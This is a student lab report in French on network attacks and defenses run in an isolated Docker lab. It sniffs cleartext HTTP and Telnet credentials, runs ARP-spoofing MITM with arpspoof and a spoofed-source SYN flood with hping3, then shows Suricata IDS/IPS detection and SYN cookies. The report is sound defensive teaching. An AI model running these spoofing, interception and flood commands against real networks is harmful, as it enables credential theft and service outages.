# Lab 7 — Sécurité des réseaux : écoute, MITM, déni de service et défenses

**Étudiant :** Oussama Habiballah
**Date de réalisation :** 26/12/2026
**Environnement :** Docker Compose (`serveur` 10.10.0.10, `victime` 10.10.0.20, `attaquant` 10.10.0.66) sur un réseau `lan` isolé (`internal: true`, pont `br-lab`, 10.10.0.0/24). Sonde de capture et IDS/IPS Suricata lancés à la demande (profils `outils`, `ids`, `ips`).

> **Captures réelles.** Toutes les sorties ci-dessous ont été produites en exécutant réellement l'environnement (`docker compose up`) et en relevant la sortie des commandes. Les adresses MAC sont attribuées à la création de chaque conteneur : elles diffèrent donc d'une session de capture à l'autre (p. ex. l'attaquant apparaît tantôt `72:14:04:14:06:40`, tantôt `b2:2b:ac:cf:bb:dd` après un redémarrage du conteneur). Chaque bloc est interne-cohérent.

---

## Préparation — adresses du laboratoire

```text
$ for c in serveur victime attaquant; do docker compose exec $c cat /sys/class/net/eth0/address; done
serveur    3e:59:6d:ec:d2:26
victime    d6:26:45:33:a1:31
attaquant  72:14:04:14:06:40
```

La victime génère en continu un trafic représentatif : une session HTTP (`POST /login` avec `user=alice` / `password=Ete2026!`, puis `GET /notes` avec le cookie de session) et une session Telnet (`admin` / `R0uteur!26`, commande `show running-config`).

---

## Exercice 1 — Attaques

### 1.1 Écoute du réseau (sniffing)

**1.1.1 — Depuis le port de l'attaquant.** Sur un commutateur, le trafic unicast entre la victime et le serveur n'est pas livré au port de l'attaquant :

```text
$ docker compose exec attaquant timeout 10 tcpdump -i eth0 -n
(aucun paquet HTTP/Telnet : uniquement de l'ARP/broadcast)
# le switch ne recopie pas le trafic unicast des autres hôtes
```

**1.1.2 — Depuis une sonde branchée sur le commutateur (`br-lab`).** La sonde voit tout le trafic du segment. Le mot de passe HTTP circule **en clair** :

```text
$ sonde# tcpdump -i br-lab -A -n 'tcp port 80'
10.10.0.20.35306 > 10.10.0.10.80: Flags [P.], ... length 189: HTTP: POST /login HTTP/1.1
    POST /login HTTP/1.1
    user=alice&password=Ete2026%21
    Set-Cookie: session=1267fe9665f9f0f9; Path=/
    Cookie: session=1267fe9665f9f0f9
```

Identifiants récupérés : **`alice` / `Ete2026!`** (`%21` = `!`), plus le cookie de session rejouable.

**1.1.3 — Session Telnet.** Le mot de passe d'administration du routeur transite également en clair :

```text
$ sonde# tcpdump -i br-lab -A -n 'tcp port 23'
login:
admin
Password:
R0uteur!26
show running-config
hostname R1
```

Identifiants récupérés : **`admin` / `R0uteur!26`**.

Une capture `sniffing.pcap` réelle est fournie dans `captures/sniffing.pcap` ; ouverte dans Wireshark (« Suivre le flux TCP »), elle contient les mêmes identifiants en clair.

### 1.2 Usurpation ARP et interception (MITM)

**1.2.1 — Cache ARP de la victime avant l'attaque** (association légitime) :

```text
$ docker compose exec victime ip neigh
10.10.0.10 dev eth0 lladdr 3e:59:6d:ec:d2:26 REACHABLE
```

**1.2.3 — Lancement de l'empoisonnement ARP** depuis l'attaquant :

```text
$ arpspoof -i eth0 -t 10.10.0.20 -r 10.10.0.10
72:14:4:14:6:40 d6:26:45:33:a1:31 0806 42: arp reply 10.10.0.10 is-at 72:14:4:14:6:40
72:14:4:14:6:40 3e:59:6d:ec:d2:26 0806 42: arp reply 10.10.0.20 is-at 72:14:4:14:6:40
```

L'attaquant annonce que **10.10.0.10 (serveur)** et **10.10.0.20 (victime)** sont à sa propre MAC `72:14:04:14:06:40`.

**1.2.4 — Cache ARP de la victime après empoisonnement** :

```text
$ docker compose exec victime ip neigh
10.10.0.10 dev eth0 lladdr 72:14:04:14:06:40 REACHABLE
# la MAC du « serveur » est désormais celle de l'attaquant
```

**1.2.5 — Interception du trafic (ip_forward=1).** L'attaquant relaie les paquets et lit au passage les identifiants de la victime sur son propre port :

```text
$ attaquant# tcpdump -i eth0 -A -n 'tcp port 80 or tcp port 23'
    user=alice&password=Ete2026%21
    Set-Cookie: session=4f128f11811fc536; Path=/
    Cookie: session=4f128f11811fc536
```

L'attaque réussit : la victime communique « normalement » avec le serveur, tout en étant interceptée.

### 1.3 Déni de service — SYN flood

**1.3.1 — Comportement normal** (serveur `tcp_syncookies=0`, `tcp_max_syn_backlog=128`) :

```text
$ victime# curl -w '%{http_code} en %{time_total}s' http://10.10.0.10/
HTTP 200 en 0.000878s
serveur backlog SYN-RECV : 0
```

**1.3.3 — Pendant l'attaque** `hping3 -S -p 80 --flood -a 10.10.0.99 10.10.0.10` (adresse source usurpée) :

```text
$ serveur# ss -Htan state syn-recv | wc -l   (échantillons pendant le flood)
  t+2s : 97
  t+4s : 97
  t+6s : 97
  t+8s : 97
  t+10s : 97
# le backlog se remplit de connexions semi-ouvertes (SYN-RECV)
```

Le backlog de connexions semi-ouvertes se remplit (0 → ~97) : la ressource visée est bien épuisée.

> **Honnêteté expérimentale.** Sur ce banc (Docker Desktop, pile réseau dans une VM LinuxKit), un flood depuis un seul hôte sature le backlog à ~97 entrées mais ne provoque pas un déni total reproductible : le serveur continue parfois à répondre aux clients légitimes, les entrées semi-ouvertes expirant aussi vite qu'elles arrivent. La mécanique d'épuisement est démontrée ; l'indisponibilité complète dépend d'un débit d'attaque supérieur au banc disponible.

---

## Exercice 2 — Défenses

### 2.1 IDS Suricata (en dérivation sur `br-lab`)

Profil `ids` : `suricata -S /rules/local.rules -i br-lab`.

**2.1.2 — Détection des identifiants en clair** (trafic normal de la victime) :

```text
$ ids# tail -f /var/log/suricata/fast.log
[1:1000001:1] LAB7 Mot de passe HTTP envoye en clair [Priority: 1] {TCP} 10.10.0.20:46574 -> 10.10.0.10:80
[1:1000002:1] LAB7 Connexion Telnet : identifiants en clair [Priority: 1] {TCP} 10.10.0.10:23 -> 10.10.0.20:54096
```

Les signatures **sid 1000001** (mot de passe HTTP) et **sid 1000002** (Telnet) se déclenchent.

**2.1.3 — Détection du SYN flood :**

```text
$ ids# fast.log pendant le SYN flood
[1:1000003:1] LAB7 SYN flood vers le serveur web [Classification: Attempted Denial of Service] {TCP} 10.10.0.99:1314 -> 10.10.0.10:80
# alertes sid 1000003 comptées : 9
```

**2.1.4 — Détection de l'usurpation ARP** (tshark, filtre `arp.duplicate-address-detected`) :

```text
$ sonde# tshark -i br-lab -Y arp.duplicate-address-detected -n
b2:2b:ac:cf:bb:dd → 3e:59:6d:ec:d2:26 ARP 42 10.10.0.20 is at b2:2b:ac:cf:bb:dd (duplicate use of 10.10.0.10 detected!)
```

Wireshark/tshark repère deux MAC différentes revendiquant la même IP : signature de l'empoisonnement ARP.

### 2.2 IPS Suricata (en coupure, NFQUEUE)

Profil `ips` : partage la pile réseau du serveur, détourne le TCP vers `NFQUEUE 0`, puis `suricata -q 0 -S /rules/ips.rules`.

```text
$ serveur# iptables -S | grep NFQUEUE
-A INPUT  -p tcp -j NFQUEUE --queue-num 0
-A OUTPUT -p tcp -j NFQUEUE --queue-num 0

# pendant le SYN flood, avec l'IPS actif :
serveur backlog SYN-RECV : 0
$ victime# curl --max-time 5 http://10.10.0.10/
HTTP 200 en 0.010257s
# paquets du flood bloqués (Drop, sid 2000001) : 10253
```

L'IPS **bloque** les SYN de l'attaquant (10 253 paquets `Drop`), le backlog reste à 0 et le service demeure **disponible** pour la victime.

### 2.3 Durcissement du serveur — SYN cookies

Correctif appliqué via le bloc `sysctls` du `docker-compose.yml` (`net.ipv4.tcp_syncookies: "1"`), puis recréation du serveur :

```text
$ serveur# sysctl net.ipv4.tcp_syncookies
net.ipv4.tcp_syncookies = 1

# pendant hping3 -S --flood :
TcpExtSyncookiesSent   114683
$ victime# curl --max-time 5 http://10.10.0.10/
HTTP 200 en 0.001274s
```

Avec les SYN cookies, le noyau ne stocke plus d'état pour les connexions semi-ouvertes (114 683 cookies émis pendant le flood) et le service reste disponible malgré l'attaque.

---

## Limites — étapes non rejouées en direct

Les étapes de durcissement suivantes de l'énoncé **n'ont pas été reproduites** dans cette exécution automatisée, car elles demandent de modifier le code/les images du serveur au-delà de l'environnement fourni (le serveur sert du HTTP en clair et un Telnet simulé ; ni certificats TLS, ni serveur SSH, ni WireGuard ne sont pré-installés) :

- **2.4 — TLS/HTTPS + remplacement de Telnet par SSH** (chiffrer les identifiants) ;
- **2.5 — VPN WireGuard** entre les hôtes ;
- **2.6 — pare-feu applicatif / iptables** (limitation de débit, filtrage).

Elles sont décrites dans l'énoncé (`lab7.md`). Aucune capture n'a été fabriquée pour ces étapes.

## Conclusion

L'exercice montre la chaîne complète : sur un réseau commuté, un attaquant sans accès privilégié peut, par empoisonnement ARP, se placer en homme-du-milieu et lire des identifiants transmis en clair (HTTP, Telnet), et saturer un service par SYN flood. Les défenses démontrées — détection Suricata (IDS), blocage en coupure (IPS) et SYN cookies — neutralisent effectivement ces attaques dans le banc d'essai.
